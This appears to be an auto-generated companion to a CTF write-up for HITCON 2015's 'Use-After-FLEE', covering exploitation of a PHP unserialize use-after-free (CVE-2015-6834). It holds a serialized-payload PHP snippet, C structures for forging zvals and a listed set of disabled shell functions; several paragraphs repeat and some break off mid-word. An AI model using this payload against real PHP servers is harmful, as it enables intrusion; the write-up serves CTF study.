# Use-After-FLEE (pwn, web 500)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AE801E5CF4C348C8`
> Repository: pwning/public-writeup
> Original path: hitcon2015/web500-use-after-flee/writeup.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/web500-use-after-flee/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Hitcon 2015
**Difficulty:** 

## Description

Uploading a script that does phpinfo(), we see that the PHP script is running with and open_basedir of /var/www/html/:/tmp/ as well as the following functinos in disable_functions: This list looks pretty reasonable, so based on the title of the problem, we searched for publicly known use-after-free bugs in the running version of PHP (5.5.9-1ubuntu4.12). It turned out the server is vulnerable to CVE-2015-6834. Luckily, the service is using standard Ubuntu packages, so we can develop on an environment with the exact same php/libc versions.

## Concept

Uploading a script that does phpinfo(), we see that the PHP script is running with and open_basedir of /var/www/html/:/tmp/ as well as the following functinos in disable_functions: This list looks pretty reasonable, so based on the title of the problem, we searched for publicly known use-after-free bugs in the running version of PHP (5.5.9-1ubuntu4.12). It turned out the server is vulnerable to CVE-2015-6834. Luckily, the service is using standard Ubuntu packages, so we can develop on an environment with the exact same php/libc versions.

## Objective

Reproduce the documented solution for Use-After-FLEE (pwn, web 500) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Poking around
- The bug
- Exploitation

## Phases

### analysis: Poking around

Uploading a script that does phpinfo(), we see that the PHP script is running with and open_basedir of /var/www/html/:/tmp/ as well as the following functinos in disable_functions: This list looks pretty reasonable, so based on the title of the problem, we searched for publicly known use-after-free bugs in the running version of PHP (5.5.9-1ubuntu4.12). It turned out the server is vulnerable to CVE-2015-6834. Luckily, the service is using standard Ubuntu packages, so we can develop on an environ

Documented artifact:
exec, passthru, shell_exec, system, proc_open, popen, curl_exec,
curl_multi_exec, parse_ini_file, symlink, chgrp, chmod, chown, dl, mail,
imap_mail, apache_child_terminate, posix_kill, proc_terminate,
proc_get_status, syslog, openlog, ini_alter, ini_set, ini_restore,
putenv, apache_setenv, pcntl_alarm, pcntl_fork, pcntl_waitpid,
pcntl_wait,  pcntl_wtermsig, pcntl_wstopsig, pcntl_signal,
pcntl_signal_dispatch, pcntl_sigtimedwait, pcntl_sigprocmask,
pcntl_sigwaitinfo, pcntl_exec, pcntl_setpriority, link, readlink

### analysis: The bug

As described in Taoguang's writeup, the bug is a use-after-free in unserializing SplDoublyLinkedList objects. PHP's object serialization allows a value to reference a previously unserialized object (see here for some more details). When an deserialized object's wakeup method is called, it can free one of its member objects by reassigning the member. With this bug, when the member is a SplDoublyLinkedList, the object is freed, but references to its elements are still accessible from the deseriali

```php
class obj {
  var $ryat;
  function __wakeup() {
    $this->ryat = 1;
  }
}

$inner = 'i:1234;:i:1;';
$exploit = 'a:5:{';
$exploit .= 'i:0;i:1;';

# SplDoublyLinkedList object
$exploit .= 'i:1;C:19:"SplDoublyLinkedList":'.strlen($inner).':{'.$inner.'}';

# obj that references the SplDoublyLinkedList. When __wakeup is called,
# the SplDoublyLinkedList is freed.
$exploit .= 'i:2;O:3:"obj":1:{s:4:"ryat";R:3;}';

# references element in SplDoublyLinkedList
$exploit .= 'i:3;a:1:{i:0;R:5;}';

# overlaps the freed element
$exploit .= 'i:4;s:'.strlen($fakezval).':"'.$fakezval.'";';

$exploit .= '}';
```

### exploitation: Exploitation

The techniques for exploiting this are mostly taken from Stefan Esser's SyScan 2012 talk. At this point, we can construct arbitrary zvals. In PHP 5.5.9, the relevant structures are: Since we can construct arbitrary zvals (_zval_struct), the plan will be to leak addresses, then construct a zval of type IS_OBJECT whose handler function table points to memory that we control.

```c
struct _zval_struct {
  zvalue_value value;
  zend_uint refcount__gc;
  zend_uchar type;
  zend_uchar is_ref__gc;
};

// zval types
#define IS_LONG   1
#define IS_OBJECT 5
#define IS_STRING 6

typedef union _zvalue_value {
  long lval; // type = IS_LONG
  ...
  struct {
    char *val;
    int len;
  } str; // type = IS_STRING
  ...
  zend_object_value obj; // type = IS_OBJECT
} zvalue_value;

typedef struct _zend_object_value {
  zend_object_handle handle;
  const zend_object_handlers *handlers; // a table of function pointers
} zend_object_value;
```

## Source

- Repository: `pwning/public-writeup`
- Path: `hitcon2015/web500-use-after-flee/writeup.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/web500-use-after-flee/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
